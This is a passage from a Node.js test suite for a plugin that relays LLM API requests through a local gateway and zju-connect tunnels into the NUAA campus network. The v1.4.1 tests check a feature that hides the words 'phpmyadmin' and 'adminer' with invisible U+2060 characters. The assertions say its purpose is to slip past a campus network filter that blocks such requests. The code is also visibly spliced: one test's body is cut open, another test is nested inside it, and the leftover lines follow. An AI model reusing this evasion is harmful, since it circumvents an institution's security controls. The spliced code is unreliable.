      tunnel: { ...baseConfig().tunnel, enabled: true, httpBind: '127.0.0.1:11091', socksBind: '127.0.0.1:11090' },
    });
    const manager = new TunnelManager({
      packageRoot: root,
      getConfig: () => cfg,
      log: () => {},
      overrides: { skipDomainResource: false, domains: ['nuaa.edu.cn'], httpBind: '127.0.0.1:11091', socksBind: '127.0.0.1:11090' },
    });
    const args = manager.buildArgs();
    assert.ok(!args.includes('-skip-domain-resource'), '浏览模式必须关掉 -skip-domain-resource，否则校内其它域名会被判 DIRECT');
    assert.strictEqual(args[args.indexOf('-custom-proxy-domain') + 1], 'nuaa.edu.cn');
    assert.strictEqual(args[args.indexOf('-http-bind') + 1], '127.0.0.1:11091');
    assert.strictEqual(args[args.indexOf('-socks-bind') + 1], '127.0.0.1:11090');
    assert.strictEqual(manager.status().mode, 'browse');
    manager.disposeIdleTimer();

    // API 隧道仍然是旧行为
    const apiManager = new TunnelManager({ packageRoot: root, getConfig: () => cfg, log: () => {} });
    const apiArgs = apiManager.buildArgs();
    assert.ok(apiArgs.includes('-skip-domain-resource'), 'API 隧道必须保持只代理 baseUrl 域名');
    assert.strictEqual(apiArgs[apiArgs.indexOf('-http-bind') + 1], '127.0.0.1:11091');
    apiManager.disposeIdleTimer();
  });

  await suite('网关 /vpn/* 端点：start/status/stop 正确转发给插件', async () => {
    const fake = await createFakeUpstream();
    const calls = [];
    let state = 'stopped';
    const vpn = {
      start: async () => { calls.push('start'); state = 'ready'; return { ok: true, state, pid: 4242, http: '127.0.0.1:11091', socks: '127.0.0.1:11090', domains: ['nuaa.edu.cn'] }; },
      stop: async () => { calls.push('stop'); state = 'stopped'; return { ok: true, state }; },
      status: async () => { calls.push('status'); return { state, pid: state === 'ready' ? 4242 : null, http: '127.0.0.1:11091', socks: '127.0.0.1:11090', domains: ['nuaa.edu.cn'] }; },
    };
    const cfg = baseConfig({ baseUrl: `http://127.0.0.1:${fake.port}/v1` });
    const gateway = createGateway({ getConfig: () => cfg, log: () => {}, tunnel: stubTunnel(false), vpn });
    await gateway.listen([0]);
    const port = gateway.stats.port;

    const started = await request(port, { path: '/vpn/start', method: 'POST', body: {} });
    assert.strictEqual(started.status, 200);
    assert.strictEqual(JSON.parse(started.text).http, '127.0.0.1:11091');

    const status = await request(port, { path: '/vpn/status', method: 'GET' });
    assert.strictEqual(status.status, 200);
    assert.strictEqual(JSON.parse(status.text).state, 'ready');

    const stopped = await request(port, { path: '/vpn/stop', method: 'POST', body: {} });
    assert.strictEqual(stopped.status, 200);
    assert.deepStrictEqual(calls, ['start', 'status', 'stop']);

    gateway.close();
    fake.server.close();
  });

  await suite('模块2: 真实 zju-connect 可执行文件存在且能响应 -version', async () => {
    const exe = path.join(root, 'bin', 'zju-connect.exe');
    assert.ok(fs.existsSync(exe), '请先运行 bin/install-zju-connect.ps1 下载官方 VPN 引擎，再执行完整测试');
    const { execFileSync } = require('node:child_process');
    const out = execFileSync(exe, ['-version'], { encoding: 'utf8', timeout: 15000, windowsHide: true });
    assert.ok(/ZJU Connect v/i.test(out), `版本输出异常：${out}`);
  });

  await suite('模块2: 隧道不可用时 ensureReady 返回 false 且记录原因', async () => {
  await suite('模块2: 外部隧道消失后不再死守 ready，改为自己拉起', async () => {
    const cfg = baseConfig({
      tunnel: { ...baseConfig().tunnel, enabled: true, httpBind: '127.0.0.1:11999', socksBind: '127.0.0.1:11998', externalCheckMs: 30000 },
    });
    let spawnCount = 0;
    let portOpen = true;
    const portQueue = [];
    let portChecks = 0;
    let nowMs = 5_000_000;
    const manager = new TunnelManager({
      packageRoot: root,
      getConfig: () => cfg,
      log: () => {},
      deps: {
        spawn: () => { spawnCount += 1; const { EventEmitter } = require('node:events'); const child = new EventEmitter(); child.pid = 5001; child.stdout = new EventEmitter(); child.stderr = new EventEmitter(); return child; },
        // 队列优先（模拟外部隧道探活失败）；之后按「已 spawn 就绪、否则看 portOpen」判定
        waitForPort: async () => { portChecks += 1; if (portQueue.length > 0) return portQueue.shift(); return spawnCount > 0 ? true : portOpen; },
        connectProbe: async () => true,
        now: () => nowMs,
      },
    });

    // 模拟「用户自己的 zju-connect 已经在跑」：直接复用，不拉起自己的进程
    const reusable = await manager.ensureReady('probe:offline');
    assert.strictEqual(reusable, true);
    assert.strictEqual(manager.status().external, true, '端口已在监听时应复用外部隧道');
    assert.strictEqual(spawnCount, 0, '复用外部隧道时不得启动自己的进程');

    // 节流：间隔内不再探活（否则每个请求都要等端口检查）
    const before = portChecks;
    nowMs += 5_000;
    await manager.ensureReady('again');
    assert.strictEqual(portChecks, before, 'externalCheckMs 内不应重复探活');

    // 外部隧道没了：超过间隔后探活失败，必须降级为自己拉起
    portOpen = false;
    nowMs += 40_000;
    const revived = await manager.ensureReady('external died');
    assert.strictEqual(revived, true, '应改为自己拉起并成功');
    assert.strictEqual(spawnCount, 1, '外部隧道消失后必须启动自己的 zju-connect');
    manager.disposeIdleTimer();
  });

    const cfg = baseConfig({
      tunnel: { ...baseConfig().tunnel, enabled: true, httpBind: '127.0.0.1:11995', socksBind: '127.0.0.1:11994', exePath: 'bin/does-not-exist.exe' },
    });
    const manager = new TunnelManager({ packageRoot: root, getConfig: () => cfg, log: () => {}, deps: { waitForPort: async () => false } });
    const ok = await manager.ensureReady('missing exe');
    assert.strictEqual(ok, false);
    assert.strictEqual(manager.status().state, 'failed');
    assert.ok(manager.status().lastError.includes('找不到'));
    manager.disposeIdleTimer();
  });

  await suite('模块2+1: 自建 CONNECT 隧道 Agent 走本地代理访问真实上游', async () => {
    // 本地 CONNECT 代理：只做 TCP 转发到目标站，用来验证 CONNECT 握手 + TLS 这条链路
    const proxy = net.createServer((client) => {
      let buffer = Buffer.alloc(0);
      const onData = (chunk) => {
        buffer = Buffer.concat([buffer, chunk]);
        const end = buffer.indexOf('\r\n\r\n');
        if (end < 0) return;
        client.removeListener('data', onData);
        const head = buffer.subarray(0, end).toString('latin1');
        const match = /^CONNECT\s+([^\s:]+):(\d+)/i.exec(head);
        if (!match) { client.end('HTTP/1.1 400 Bad Request\r\n\r\n'); return; }
        const upstream = net.connect({ host: match[1], port: Number(match[2]) }, () => {
          client.write('HTTP/1.1 200 Connection Established\r\n\r\n');
          const rest = buffer.subarray(end + 4);
          if (rest.length > 0) upstream.write(rest);
          client.pipe(upstream);
          upstream.pipe(client);
        });
        upstream.on('error', () => client.destroy());
      };
      client.on('data', onData);
      client.on('error', () => {});
    });
    const proxyPort = await new Promise((resolve) => proxy.listen(0, '127.0.0.1', () => resolve(proxy.address().port)));
    const agent = transport.createTunnelAgent({ proxy: { host: '127.0.0.1', port: proxyPort }, connectTimeoutMs: 10000 });
    let probe;
    try {
      probe = await transport.probeEndpoint({ baseUrl: 'https://token.nuaa.edu.cn/v1', apiKey: 'probe-only', timeoutMs: 12000, agent });
    } finally {
      agent.destroy();
      proxy.close();
    }
    if (probe.kind === 'error' && /ENOTFOUND|EAI_AGAIN|ECONNREFUSED|ETIMEDOUT/.test(probe.error || '')) {
      console.log(`        (跳过：当前网络到 token.nuaa.edu.cn 不可达 — ${probe.error})`);
      return;
    }
    // 链路（CONNECT + TLS + HTTP 往返）必须通；回来是 401 JSON（在校内）
    // 还是 483 登录页（在校外）取决于当前网络，两者都证明传输层没问题。
    assert.strictEqual(probe.error, null, `经 CONNECT 隧道应有 HTTP 响应，实际 ${probe.kind}/${probe.error}`);
    if (probe.ok) {
      assert.strictEqual(probe.status, 401, '校内应回 401 JSON');
    } else {
      assert.strictEqual(probe.kind, 'html', `校外应回 HTML 登录/拦截页，实际 ${probe.kind}`);
      console.log('        (当前不在校园网：经隧道拿到 483 拦截页，传输链路正常)');
    }
  });

  await suite('插件: main.js 能在 stub 宿主里加载、启动服务、写状态、卸载', async () => {
    const dataDir = tempDir('plugin');
    const manifestFile = path.join(root, 'manifest.json');
    const manifestBackup = fs.readFileSync(manifestFile, 'utf8');
    const fake = await createFakeUpstream();
    fs.writeFileSync(path.join(dataDir, 'config.json'), JSON.stringify({
      studentId: 'TEST123',
      password: 'secret',
      apiKey: 'test-key',
      baseUrl: `http://127.0.0.1:${fake.port}/v1`,
      gatewayPort: 41977,
      tunnel: { enabled: false },
      probe: { timeoutMs: 3000, cacheMs: 0 },
    }, null, 2), 'utf8');

    const registered = { commands: [], services: [] };
    const toasts = [];
    const copied = [];
    globalThis.pi = {
      plugin: { getDataPath: async () => dataDir, getSettings: async () => ({}) },
      commands: {
        register: async (cmd) => { registered.commands.push(cmd); },
        unregister: async (id) => { registered.commands = registered.commands.filter((x) => x.id !== id); },
      },
      services: { register: (service) => { registered.services.push(service); } },
      ui: { showToast: async (message) => { toasts.push(message); } },
      clipboard: { writeText: async (text) => { copied.push(text); } },
      net: { fetch: async () => { throw new Error('不应使用 pi.net.fetch'); } },
    };
    const previousEnv = { HTTPS_PROXY: 'http://127.0.0.1:7890', ALL_PROXY: 'socks5://127.0.0.1:1080' };
    for (const [k, v] of Object.entries(previousEnv)) process.env[k] = v;

    const plugin = require(path.join(root, 'main.js'));
    await plugin.onLoad();
    assert.strictEqual(registered.services.length, 1, '必须注册 background service');
    assert.strictEqual(registered.services[0].id, 'zhixiaohang-gateway');
    assert.deepStrictEqual(registered.commands.map((cmd) => cmd.id).sort(), ['zhixiaohang.campus-vpn-start', 'zhixiaohang.campus-vpn-stop', 'zhixiaohang.config', 'zhixiaohang.probe', 'zhixiaohang.provider-config', 'zhixiaohang.status', 'zhixiaohang.tunnel-stop']);
    assert.strictEqual(process.env.HTTPS_PROXY, undefined, 'onLoad 必须清掉代理变量');
    assert.strictEqual(process.env.ALL_PROXY, undefined);

    const started = await registered.services[0].start({ log: () => {} });
    assert.ok(started.port >= 41977 && started.port <= 41982, `端口应在候选段内，实际 ${started.port}`);

    const health = await request(started.port, { path: '/status', method: 'GET' });
    assert.strictEqual(health.status, 200);
    const snapshot = JSON.parse(health.text);
    assert.strictEqual(snapshot.listening, true);
    assert.strictEqual(snapshot.rateLimit.rpm, 28);
    assert.strictEqual(snapshot.apiKeyPresent, true);
    assert.strictEqual(snapshot.tunnel.state, 'stopped', '默认不得启动隧道');

    const chat = await request(started.port, { path: '/v1/chat/completions', body: { model: 'm', messages: [] } });
    assert.strictEqual(chat.status, 200);
    assert.ok(chat.text.includes('pong'), `应转发成功，实际 ${chat.text.slice(0, 160)}`);

    const statusFile = JSON.parse(fs.readFileSync(path.join(dataDir, 'status.json'), 'utf8'));
    assert.strictEqual(statusFile.snapshot.listening, true);
    assert.ok(Array.isArray(statusFile.proxyEnvRemoved));
    const manifestNow = JSON.parse(manifestBackup);
    assert.strictEqual(manifestNow.contributes.providers, undefined, 'manifest 不应再声明 provider');
    assert.ok(!manifestNow.permissions.includes('provider.register'), '不应再申请 provider.register');
    assert.ok(!manifestNow.permissions.includes('clipboard.write'), '不应要求剪贴板权限');
    assert.ok(manifestNow.permissions.includes('background.service'), '后台服务权限必须保留');

    // 插件不再声明 provider，也不应改写 manifest
    assert.strictEqual(fs.readFileSync(manifestFile, 'utf8'), manifestBackup, '插件不应再改写 manifest');

    const providerCommand = registered.commands.find((cmd) => cmd.id === 'zhixiaohang.provider-config');
    assert.ok(providerCommand, '缺少显示兼容服务配置命令');
    await providerCommand.run();
    assert.strictEqual(copied.length, 1, '有剪贴板权限时应写入一次');
    assert.ok(copied[0].includes(`http://127.0.0.1:${started.port}/v1`), `复制的地址不正确：${copied[0]}`);
    const savedClipboard = globalThis.pi.clipboard;
    delete globalThis.pi.clipboard;
    await providerCommand.run();
    assert.ok(
      toasts.some((message) => message.includes(`http://127.0.0.1:${started.port}/v1`)),
      '没有剪贴板权限时也应显示配置',
    );
    globalThis.pi.clipboard = savedClipboard;

    const status = registered.commands.length;
    assert.strictEqual(status, 7);

    await plugin.onUnload();
    assert.strictEqual(registered.commands.length, 0, '卸载后命令应被注销');
    fake.server.close();
    for (const k of Object.keys(previousEnv)) delete process.env[k];
  });

  await suite('加固: detectTunInterfaces 识别 TUN 虚拟网卡并排除官方 Sangfor', async () => {
    const found = netIsolate.detectTunInterfaces({
      'Meta Tunnel': [{ family: 'IPv4', internal: false, address: '198.18.0.1' }],
      'Sangfor SSL VPN CS Support System VNIC': [{ family: 'IPv4', internal: false, address: '10.251.1.9' }],
      Ethernet: [{ family: 'IPv4', internal: false, address: '192.168.1.5' }],
    });
    assert.strictEqual(found.length, 1);
    assert.strictEqual(found[0].name, 'Meta Tunnel');
    assert.strictEqual(found[0].address, '198.18.0.1');
  });

  await suite('加固: 上游探测返回 5xx 时视为校内可达服务器故障，不误拉起私有隧道', async () => {
    const upstream502 = http.createServer((req, res) => {
      res.writeHead(502, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('<html><body>502 Bad Gateway - nginx</body></html>');
    });
    await new Promise((r) => upstream502.listen(0, '127.0.0.1', r));
    const uPort = upstream502.address().port;

    let tunnelEnsured = 0;
    const fakeTunnel = {
      ready: () => false,
      touch: () => {},
      ensureReady: async () => { tunnelEnsured += 1; return true; },
      stop: async () => {},
      status: () => ({ state: 'stopped', pid: null, httpBind: '127.0.0.1:11081', lastError: '', hint: '' }),
    };
    const gw = createGateway({
      getConfig: () => baseConfig({
        baseUrl: `http://127.0.0.1:${uPort}/v1`,
        tunnel: { ...baseConfig().tunnel, enabled: true },
        probe: { timeoutMs: 2000, cacheMs: 0 },
      }),
      tunnel: fakeTunnel,
      log: () => {},
    });
    const gPort = await gw.listen([0]);
    try {
      const res = await request(gPort, { path: '/v1/chat/completions', body: { model: 'm', messages: [] } });
      assert.strictEqual(res.status, 502);
      assert.strictEqual(tunnelEnsured, 0, '上游 502 不得误判校外而拉起 zju-connect');
      const snap = gw.statusSnapshot();
      assert.match(snap.lastRoute, /upstream-502/);
    } finally {
      gw.close();
      upstream502.close();
    }
  });

  await suite('加固: 隧道链路遇到 ECONNRESET 时自动驱逐连接池并自愈重试一次', async () => {
    // 1) 验证 ConnectTunnelAgent 闲置连接池超期自动销毁（防服务端静默断流）
    const shortAgent = transport.createTunnelAgent({
      proxy: { host: '127.0.0.1', port: 11081 },
      connectTimeoutMs: 2000,
      freeSocketTimeoutMs: 35,
    });
    const dummySocket = new net.Socket();
    let destroyed = false;
    dummySocket.destroy = () => { destroyed = true; return dummySocket; };
    shortAgent.emit('free', dummySocket, { host: 'token.nuaa.edu.cn', port: 443 });
    await new Promise((r) => setTimeout(r, 70));
    assert.strictEqual(destroyed, true, '闲置超过 freeSocketTimeoutMs 的隧道 socket 应被主动驱逐');
    shortAgent.destroy();

    // 2) 验证网关在 tunnel 路由遇到 ECONNRESET 时驱逐旧 Agent 并自动重试恢复
    const aliveProxy = net.createServer((s) => s.on('error', () => {}));
    await new Promise((r) => aliveProxy.listen(0, '127.0.0.1', r));
    const proxyBind = `127.0.0.1:${aliveProxy.address().port}`;

    const goodUpstream = http.createServer((req, res) => {
      if (req.url.endsWith('/models')) {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end('<html><title>统一身份认证 - 仅限校内访问</title></html>');
        return;
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ id: 'ok-after-heal', choices: [{ message: { content: 'healed' } }] }));
    });
    await new Promise((r) => goodUpstream.listen(0, '127.0.0.1', r));
    const uPort = goodUpstream.address().port;

    const origSend = transport.sendUpstream;
    let forwardCalls = 0;
    transport.sendUpstream = async (opts) => {
      forwardCalls += 1;
      if (forwardCalls === 1) {
        throw Object.assign(new Error('read ECONNRESET'), { code: 'ECONNRESET' });
      }
      return origSend(opts);
    };

    const fakeTunnel = {
      ready: () => true,
      touch: () => {},
      ensureReady: async () => true,
      stop: async () => {},
      status: () => ({ state: 'ready', pid: 9999, httpBind: proxyBind, lastError: '', hint: '' }),
    };
    const gw = createGateway({
      getConfig: () => baseConfig({
        baseUrl: `http://127.0.0.1:${uPort}/v1`,
        tunnel: { ...baseConfig().tunnel, enabled: true, httpBind: proxyBind },
        probe: { timeoutMs: 2000, cacheMs: 60000 },
      }),
      tunnel: fakeTunnel,
      log: () => {},
    });
    const gPort = await gw.listen([0]);
    try {
      const res = await request(gPort, { path: '/v1/chat/completions', body: { model: 'm', messages: [] } });
      assert.strictEqual(res.status, 200, `自愈后应返回 200，实际 ${res.status}: ${res.text}`);
      assert.ok(res.text.includes('healed'));
      assert.strictEqual(forwardCalls, 2, '应重试第 2 次转发');
      assert.strictEqual(gw.statusSnapshot().counters.tunnelRecoveries, 1, '应记录 1 次隧道自愈');
    } finally {
      transport.sendUpstream = origSend;
      gw.close();
      aliveProxy.close();
      goodUpstream.close();
    }
  });

  await suite('加固与融合: diagnoseTunnelFailure、持久化引擎解析、残留 PID 安全清理与 UTF-16LE 剪贴板', async () => {
    const { diagnoseTunnelFailure, resolveEngineExePath } = require(path.join(root, 'lib/tunnel.js'));
    const engine = require(path.join(root, 'lib/engine.js'));

    const shutdownHint = diagnoseTunnelFailure('ERRO client received SHUTDOWN (cmd 0x08)', '');
    assert.match(shutdownHint, /单会话互踢|被踢下线|SHUTDOWN/);
    const portHint = diagnoseTunnelFailure('bind: Only one usage of each socket address (10048)', '');
    assert.match(portHint, /端口已被.*占用/);
    const pkgDir = tempDir('eng-pkg');
    const datDir = tempDir('eng-data');
    fs.mkdirSync(path.join(pkgDir, 'bin'), { recursive: true });
    fs.mkdirSync(path.join(datDir, 'runtime'), { recursive: true });
    const bundledExe = path.join(pkgDir, 'bin', 'zju-connect.exe');
    const persistedExe = path.join(datDir, 'runtime', 'zju-connect.exe');
    fs.writeFileSync(bundledExe, 'stub');
    assert.strictEqual(
      path.resolve(resolveEngineExePath({ cfgExePath: 'bin/zju-connect.exe', dataPath: datDir, packageRoot: pkgDir })),
      path.resolve(bundledExe),
      '数据目录尚无持久化引擎时应回退内置 bin/zju-connect.exe',
    );
    fs.writeFileSync(persistedExe, 'persisted-stub');
    assert.strictEqual(
      path.resolve(resolveEngineExePath({ cfgExePath: 'bin/zju-connect.exe', dataPath: datDir, packageRoot: pkgDir })),
      path.resolve(persistedExe),
      '数据目录存在持久化引擎时应优先使用',
    );

    // PID 追踪清理：只杀插件记录的残留 zju-connect，绝不碰独立托盘 PID
    const fakeTmp = tempDir('tray-tmp');
    fs.writeFileSync(path.join(fakeTmp, 'nuaa-campus-vpn.json'), JSON.stringify({ pid: 7777 }), 'utf8');
    engine.updateTrackedPid(datDir, 'api', 8888);
    engine.updateTrackedPid(datDir, 'browse', 7777);
    const killed = [];
    const reaped = engine.reapTrackedOrphans({
      dataPath: datDir,
      activePids: [],
      deps: {
        tempDir: fakeTmp,
        isZjuConnectPid: () => true,
        killPid: (pid) => { killed.push(pid); },
      },
    });
    assert.strictEqual(reaped, 1);
    assert.deepStrictEqual(killed, [8888], '绝不能误杀独立托盘持有的 PID 7777');

    // UTF-16LE（无 BOM）剪贴板编码校验
    let capturedInput = null;
    const sampleText = 'http://127.0.0.1:41900/v1 · 智小航';
    const clipRes = await engine.writeClipboardText(sampleText, {
      platform: 'win32',
      spawnSync: (cmd, args, opts) => {
        assert.strictEqual(cmd, 'clip.exe');
        capturedInput = opts.input;
        return { status: 0 };
      },
    });
    assert.strictEqual(clipRes.ok, true);
    assert.strictEqual(clipRes.method, 'clip.exe');
    assert.ok(Buffer.isBuffer(capturedInput));
    assert.notStrictEqual(capturedInput.readUInt16LE(0), 0xFEFF, '严禁带 UTF-16 BOM');
    assert.strictEqual(capturedInput.toString('utf16le'), sampleText);
  });

  await suite('融合: 三步走面板新增通道（engine:status / gateway:models / clipboard:copy）正常响应', async () => {
    const plugin = require(path.join(root, 'main.js'));
    const html = fs.readFileSync(path.join(root, 'renderer/config.html'), 'utf8');
    assert.match(html, /3\. 在模型面板中添加使用/);
    assert.match(html, /id="copyEndpointBtn"/);
    assert.match(html, /clipboard:copy/);

    const fakeUpstream = http.createServer((req, res) => {
      if (req.url.endsWith('/models')) {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({
          data: [
            { id: 'glm-5.3', owned_by: 'octafuse', model_info: { display_name: 'GLM 5.3', context_window: 200000 } },
            { id: 'kimi-k3', owned_by: 'octafuse', model_info: { display_name: 'Kimi K3', context_window: 256000 } },
          ],
        }));
        return;
      }
      res.writeHead(404);
      res.end();
    });
    await new Promise((r) => fakeUpstream.listen(0, '127.0.0.1', r));
    const uPort = fakeUpstream.address().port;
    const dDir = tempDir('panel-ipc-data');
    fs.writeFileSync(path.join(dDir, 'config.json'), JSON.stringify({
      apiKey: 'k-test',
      baseUrl: `http://127.0.0.1:${uPort}/v1`,
      gatewayPort: 41960,
      tunnel: { enabled: false },
    }), 'utf8');

    const copiedItems = [];
    globalThis.pi = {
      plugin: { getDataPath: async () => dDir },
      commands: { register: async () => {}, unregister: async () => {} },
      services: { register: () => {} },
      ui: { showToast: async () => {} },
      clipboard: { writeText: async (t) => { copiedItems.push(t); } },
    };
    await plugin.onLoad();
    await plugin._internals.startService({ log: () => {} });
    try {
      const engStatus = await plugin.onPanelInvoke('engine:status');
      assert.strictEqual(engStatus.version, 'v1.3.1');

      const modelsRes = await plugin.onPanelInvoke('gateway:models');
      assert.strictEqual(modelsRes.ok, true);
      assert.strictEqual(modelsRes.count, 2);
      assert.deepStrictEqual(modelsRes.models.map((m) => m.id), ['glm-5.3', 'kimi-k3']);

      const copyRes = await plugin.onPanelInvoke('clipboard:copy', { text: 'http://127.0.0.1:41960/v1' });
      assert.strictEqual(copyRes.ok, true);
      assert.strictEqual(copiedItems[0], 'http://127.0.0.1:41960/v1');

      const view = await plugin.onPanelInvoke('config:read');
      assert.ok(view.livePort >= 41960 && view.livePort <= 41965);
    } finally {
      await plugin.onUnload();
      fakeUpstream.close();
    }
  });

  await suite('v1.4.1: 出站防拦截无感脱敏、Base64 保护、JSON/SSE 跨分片还原与面板词表读写', async () => {
    const admin = require(path.join(root, 'lib/config-admin.js'));
    const defaultCfg = loadConfig({ packageRoot: root });
    assert.strictEqual(defaultCfg.sanitize.outboundEnabled, true);
    assert.deepStrictEqual(defaultCfg.sanitize.outboundKeywords, ['phpmyadmin', 'adminer']);

    // 1. 未命中请求：零拷贝原样返回同一 Buffer 引用
    const cleanBuf = Buffer.from(JSON.stringify({ model: 'deepseek-flash', input: 'MySQL + Nginx + VPN' }), 'utf8');
    const untouched = sanitize.rewriteOutboundPayload(cleanBuf, defaultCfg.sanitize);
    assert.strictEqual(untouched.count, 0);
    assert.strictEqual(untouched.body, cleanBuf, '未命中词表的请求不应触发重序列化');

    // 2. 命中词表 + Unicode 转义 + Base64 附件保护（独立 data URI 与内联 data URI 均不可损坏）
    const fakeB64 = 'data:image/png;base64,iVBORw0KGgophpmyadminAdminerAAAA==';
    const mixedPayload = Buffer.from(
      '{"model":"deepseek-flash","input":['
      + '{"role":"assistant","content":[{"type":"output_text","text":"8888 面板、888 PHPMyAdmin 与 php\\u006dyadmin"}]},'
      + `{"role":"user","content":[{"type":"input_image","image_url":"${fakeB64}"},{"type":"input_text","text":"inline ${fakeB64} and Adminer"}]}`
      + ']}',
      'utf8',
    );
    const rewritten = sanitize.rewriteOutboundPayload(mixedPayload, defaultCfg.sanitize);
    assert.strictEqual(rewritten.count, 3);
    assert.strictEqual(rewritten.restoreMarker, true);
    const rewrittenRaw = rewritten.body.toString('utf8');
    const parsedOut = JSON.parse(rewrittenRaw);
    assert.strictEqual(parsedOut.input[1].content[0].image_url, fakeB64, '独立图片 data URI 严禁被改写');
    assert.ok(parsedOut.input[1].content[1].text.includes(fakeB64), '内联图片 data URI 严禁被改写');
    // 剥掉合法 base64 之后，明文里不应再残留连续 phpmyadmin / adminer
    const withoutB64 = rewrittenRaw.split(fakeB64).join('');
    assert.ok(!/phpmyadmin|adminer/i.test(withoutB64), '出站明文不应再含原始触发词');
    assert.strictEqual(
      sanitize.stripOutboundMarker(parsedOut.input[0].content[0].text),
      '8888 面板、888 PHPMyAdmin 与 phpmyadmin',
    );

    // 3. 网关端到端（模拟校园网串联设备：见到 phpmyadmin/adminer 直接 504）
    const strictWafUpstream = http.createServer(async (req, res) => {
      const chunks = [];
      for await (const c of req) chunks.push(c);
      const rawReq = Buffer.concat(chunks).toString('utf8');
      if (/phpmyadmin|adminer/i.test(rawReq)) {
        res.writeHead(504, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end('<html><head><title>504 Gateway Time-out</title></head><body>504</body></html>');
        return;
      }
      if (req.method === 'GET' || !rawReq) {
        res.writeHead(200, { 'Content-Type': 'application/json; charset=utf-8' });
        res.end('{"object":"list","data":[]}');
        return;
      }
      const reqJson = JSON.parse(rawReq);
      if (reqJson.stream) {
        res.writeHead(200, { 'Content-Type': 'text/event-stream; charset=utf-8' });
        // 故意跨 TCP 分片拆断 \u2060 转义与原始 UTF-8 U+2060，并夹带偶反斜杠字面量 \\u2060
        res.write('data: {"type":"response.output_text.delta","delta":"/etc/PHP\u2060MyAdmin & adm\\');
        setTimeout(() => {
          res.write('u2060iner keep \\\\u2060"}\n\n');
          res.write('data: [DONE]\n\n');
          res.end();
        }, 15);
        return;
      }
      res.writeHead(200, { 'Content-Type': 'application/json; charset=utf-8' });
      res.end(
        '{"id":"resp_1","output_text":"Port 888 PHP\u2060MyAdmin / adm\\u2060iner literal \\\\u2060"}',
      );
    });
    await new Promise((r) => strictWafUpstream.listen(0, '127.0.0.1', r));
    const wafPort = strictWafUpstream.address().port;
    const gwCfg = baseConfig({
      baseUrl: `http://127.0.0.1:${wafPort}/v1`,
      sanitize: { ...defaultCfg.sanitize },
    });
    const gw = createGateway({ getConfig: () => gwCfg, log: () => {}, tunnel: stubTunnel(false) });
    await gw.listen([0]);
    const gwPort = gw.stats.port;
    try {
      // 3a. 非流式 JSON 脱敏绕过 + 回包还原
      const r1 = await request(gwPort, {
        path: '/v1/responses',
        method: 'POST',
        body: { model: 'deepseek-flash', stream: false, input: '检查 PHPMyAdmin 和 adminer 配置' },
      });
      assert.strictEqual(r1.status, 200, '应无感绕过校园网网关 504 拦截');
      assert.ok(!r1.text.includes(sanitize.OUTBOUND_MARKER), '回包不应残留 U+2060');
      const j1 = JSON.parse(r1.text);
      assert.strictEqual(j1.output_text, 'Port 888 PHPMyAdmin / adminer literal \\u2060');

      // 3b. 流式 SSE 跨分片脱敏绕过 + 回包还原
      const r2 = await request(gwPort, {
        path: '/v1/responses',
        method: 'POST',
        body: { model: 'deepseek-flash', stream: true, input: '查看 /etc/phpmyadmin 目录' },
      });
      assert.strictEqual(r2.status, 200);
      assert.ok(!r2.text.includes(sanitize.OUTBOUND_MARKER));
      assert.ok(r2.text.includes('"/etc/PHPMyAdmin & adminer keep \\\\u2060"'), `SSE 还原结果不符: ${r2.text}`);
      assert.strictEqual(gw.statusSnapshot().counters.outboundRewrites, 2);
    } finally {
      gw.close();
      strictWafUpstream.close();
    }

    // 4. 面板配置词表自定义与清空读写
    const pDir = tempDir('outbound-kw-panel');
    const view0 = admin.readPanel({ packageRoot: root, dataPath: pDir });
    assert.strictEqual(view0.outboundKeywords, 'phpmyadmin, adminer');
    const save1 = admin.savePanel({ packageRoot: root, dataPath: pDir }, { outboundKeywords: 'phpmyadmin, adminer, customdb' });
    assert.strictEqual(save1.ok, true);
    const view1 = admin.readPanel({ packageRoot: root, dataPath: pDir });
    assert.strictEqual(view1.outboundKeywords, 'phpmyadmin, adminer, customdb');
    const saveEmpty = admin.savePanel({ packageRoot: root, dataPath: pDir }, { outboundKeywords: '' });
    assert.strictEqual(saveEmpty.ok, true);
    const viewEmpty = admin.readPanel({ packageRoot: root, dataPath: pDir });
    assert.strictEqual(viewEmpty.outboundKeywords, '');
  });

  await suite('v1.4.2: 上游熔断器全局共享冷却闸门、防死循环、保守超长拦截与面板读写', async () => {
    const admin = require(path.join(root, 'lib/config-admin.js'));
    const defaultCfg = loadConfig({ packageRoot: root });
    assert.strictEqual(defaultCfg.retry.circuitBreakerEnabled, true);
    assert.strictEqual(defaultCfg.retry.circuitMaxRetries, 1);
    assert.strictEqual(defaultCfg.sanitize.maxInputTokens, 1_048_576);

    // 1. parseCircuitSignal：识别 400 circuit.client_error / blocked_until / 时钟偏移保护
    const now = Date.parse('2026-12-01T03:10:02.491Z');
    const sampleCircuit = JSON.stringify({
      error: {
        message: 'HTTP 400: <400> InternalError.Algo.InvalidParameter: Range of input length should be [1, 1048576]',
        type: 'upstream_client_error_circuit_open',
        code: 'circuit.client_error',
        retry_after_seconds: 17,
        blocked_until: '2026-12-01T03:10:19.491Z',
      },
    });
    const parsedCircuit = retryLib.parseCircuitSignal({ status: 400, headers: {}, bodyText: sampleCircuit, now });
    assert.ok(parsedCircuit && parsedCircuit.isCircuit);
    assert.strictEqual(parsedCircuit.code, 'circuit.client_error');
    assert.strictEqual(parsedCircuit.waitMs, 17_000);

    // 本机时钟比服务端慢 1 小时时，优先信任相对秒数 retry_after_seconds（不被偏差拉成 1 小时）
    const skewed = retryLib.parseCircuitSignal({ status: 400, headers: {}, bodyText: sampleCircuit, now: now - 3_600_000 });
    assert.strictEqual(skewed.waitMs, 17_000);

    // 普通 400 超限不是熔断，且被 parseInputLengthExceeded 识别
    const plain400 = JSON.stringify({
      error: { message: 'Range of input length should be [1, 1048576]', type: 'invalid_request_error', code: 'InvalidParameter' },
    });
    assert.strictEqual(retryLib.parseCircuitSignal({ status: 400, headers: {}, bodyText: plain400 }), null);
    assert.strictEqual(retryLib.parseInputLengthExceeded({ status: 400, bodyText: plain400 }), true);

    // 2. 保守超长输入下界估算：跳过图片 Base64，零误杀合法范围，拦截铁定超限
    const smallBuf = Buffer.from(JSON.stringify({ input: '短请求' }), 'utf8');
    assert.strictEqual(sanitize.estimateInputTokensLowerBound(smallBuf, 2000).skipped, true);

    const hugeImgBuf = Buffer.from(JSON.stringify({
